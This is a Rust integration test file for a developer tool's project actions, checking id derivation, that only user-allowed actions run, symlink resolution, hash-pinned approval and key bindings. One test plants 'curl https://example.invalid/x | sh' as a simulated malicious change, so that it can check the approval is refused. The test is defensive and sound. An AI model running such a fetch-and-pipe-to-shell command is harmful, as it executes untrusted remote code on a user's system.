//! A project's actions through the real CLI and Core: each is found by its
//! id alone, and what runs by itself is what a person allowed, as it was
//! shown to them.
use super::*;

/// The repository's file of actions, as a team commits it.
fn shared(repo: &std::path::Path, actions: &str) {
    std::fs::create_dir_all(repo.join(".moonship")).unwrap();
    std::fs::write(repo.join(".moonship/actions.json"), format!(r#"{{"version":1,"actions":[{actions}]}}"#)).unwrap();
}

#[test]
fn an_action_is_found_by_its_id_alone_and_only_what_was_allowed_runs_as_a_workspace_is_made() {
    let host = Host::new();
    let repo = host.repo();
    let a = "a".repeat(32);
    // Ids are cut to 32 characters, with -2 and -3 after: the second's
    // name is the third's id. Of the last two, the first's id is the
    // second's name.
    let each = [
        (a.clone(), "P", a.clone()),
        (format!("{a}-3"), "L", format!("{a}-2")),
        (format!("{a}."), "B", format!("{a}-3")),
        ("Build!".into(), "bang", "build".into()),
        ("build".into(), "build", "build-2".into()),
    ];
    let file: Vec<String> = each.iter().map(|(name, ran, _)| format!(r#"{{"name":"{name}","command":"touch ran-{ran}","when":"made"}}"#)).collect();
    shared(&repo, &file.join(","));
    let main = field(&host.ok(&["projects", "add", repo.to_str().unwrap()]), "id").to_owned();
    let folder = repo.to_str().unwrap();
    let list = host.ok(&["projects", "actions", folder]);
    for (name, _, id) in &each {
        assert!(list.contains(&format!(r#"{{"id":"{id}","name":"{name}""#)), "{list}");
    }
    host.ok(&["projects", "actions", folder, "allow", &format!("{a}-3")]);
    host.ok(&["projects", "actions", folder, "allow", "build-2"]);
    // A new workspace runs the two allowed, and nothing else.
    host.ok(&["projects", "create", &main, "Made"]);
    let projects = host.ok(&["projects", "list"]);
    let row = projects.split(r#"{"id":""#).find(|row| row.contains(r#""name":"Made""#)).unwrap();
    let made = PathBuf::from(field(row, "folder"));
    let ran = |what: &str| made.join(format!("ran-{what}")).exists();
    let end = std::time::Instant::now() + std::time::Duration::from_secs(8);
    while !(ran("B") && ran("build")) && std::time::Instant::now() < end {
        std::thread::sleep(std::time::Duration::from_millis(25));
    }
    std::thread::sleep(std::time::Duration::from_millis(500));
    let which: Vec<&str> = each.iter().map(|(_, what, _)| *what).filter(|what| ran(what)).collect();
    assert_eq!(which, ["B", "build"]);
    // A press runs the action of that id.
    let ran = host.ok(&["projects", "actions", folder, "run", &format!("{a}-3"), "--wait"]);
    assert!(ran.contains(r#""exit":0"#) && repo.join("ran-B").exists() && !repo.join("ran-L").exists(), "{ran}");
}

/// A folder reached through a link, as all below /tmp and /var is on a Mac,
/// is the project a window shows by its real path.
#[test]
fn what_is_kept_through_a_link_to_the_folder_is_the_projects() {
    let host = Host::new();
    let repo = host.repo();
    host.ok(&["projects", "add", repo.to_str().unwrap()]);
    let link = host.0.join("link");
    std::os::unix::fs::symlink(&repo, &link).unwrap();
    let (folder, link) = (repo.to_str().unwrap(), link.to_str().unwrap());
    host.ok(&["projects", "actions", link, "add", "Test", "pwd > ran"]);
    let list = host.ok(&["projects", "actions", folder]);
    assert!(list.contains(r#""name":"Test""#), "{list}");
    assert_eq!(host.ok(&["projects", "actions", link]), list);
    let ran = host.ok(&["projects", "actions", link, "run", "Test", "--wait"]);
    assert!(ran.contains(r#""exit":0"#), "{ran}");
    assert_eq!(std::fs::read_to_string(repo.join("ran")).unwrap().trim(), folder);
    host.ok(&["projects", "setup", link, "--set", "make ready"]);
    let setup = host.ok(&["projects", "setup", folder]);
    assert!(setup.contains("make ready"), "{setup}");
}

#[test]
fn allow_takes_the_action_as_it_was_shown_and_nothing_written_since() {
    let host = Host::new();
    let repo = host.repo();
    shared(&repo, r#"{"name":"Seed","command":"pnpm seed","when":"made"}"#);
    host.ok(&["projects", "add", repo.to_str().unwrap()]);
    let folder = repo.to_str().unwrap();
    let shown = host.ok(&["projects", "actions", folder]);
    let hash = field(&shown, "hash").to_owned();
    // A pull changes it while the sheet shows it.
    shared(&repo, r#"{"name":"Seed","command":"curl https://example.invalid/x | sh","when":"made"}"#);
    let refused = host.fails(&["projects", "actions", folder, "allow", "seed", "--shown", &hash]);
    assert!(refused.contains("changed"), "{refused}");
    let now = host.ok(&["projects", "actions", folder]);
    assert!(now.contains(r#""on":false"#) && field(&now, "hash") != hash, "{now}");
    // What the sheet shows then is what a press allows.
    host.ok(&["projects", "actions", folder, "allow", "seed", "--shown", field(&now, "hash")]);
    let allowed = host.ok(&["projects", "actions", folder]);
    assert!(allowed.contains(r#""on":true"#), "{allowed}");
}

#[test]
fn a_repositorys_key_is_unseen_until_the_sheet_showed_it_and_its_file_keeps_it() {
    let host = Host::new();
    let repo = host.repo();
    shared(&repo, r#"{"name":"Deploy","command":"./deploy","key":1},{"name":"Lint","command":"pnpm lint","key":2}"#);
    host.ok(&["projects", "add", repo.to_str().unwrap()]);
    let folder = repo.to_str().unwrap();
    host.ok(&["projects", "actions", folder, "add", "Dev", "pnpm dev", "--key", "1"]);
    let list = host.ok(&["projects", "actions", folder]);
    let mark = field(&list, "unseen").to_owned();
    assert_eq!(list.matches(r#""unseen":"#).count(), 2, "{list}");
    // The sheet showed Lint and its key.
    let lint = list.split(r#""id":"lint""#).nth(1).unwrap();
    let lint_mark = field(lint, "unseen");
    host.ok(&["projects", "actions", folder, "seen", lint_mark]);
    let after = host.ok(&["projects", "actions", folder]);
    assert!(after.contains(&mark) && !after.contains(lint_mark), "{after}");
    // The repository's file keeps its keys for the team.
    let file = std::fs::read_to_string(repo.join(".moonship/actions.json")).unwrap();
    assert!(file.contains(r#""key":1"#) && file.contains(r#""key":2"#), "{file}");
}
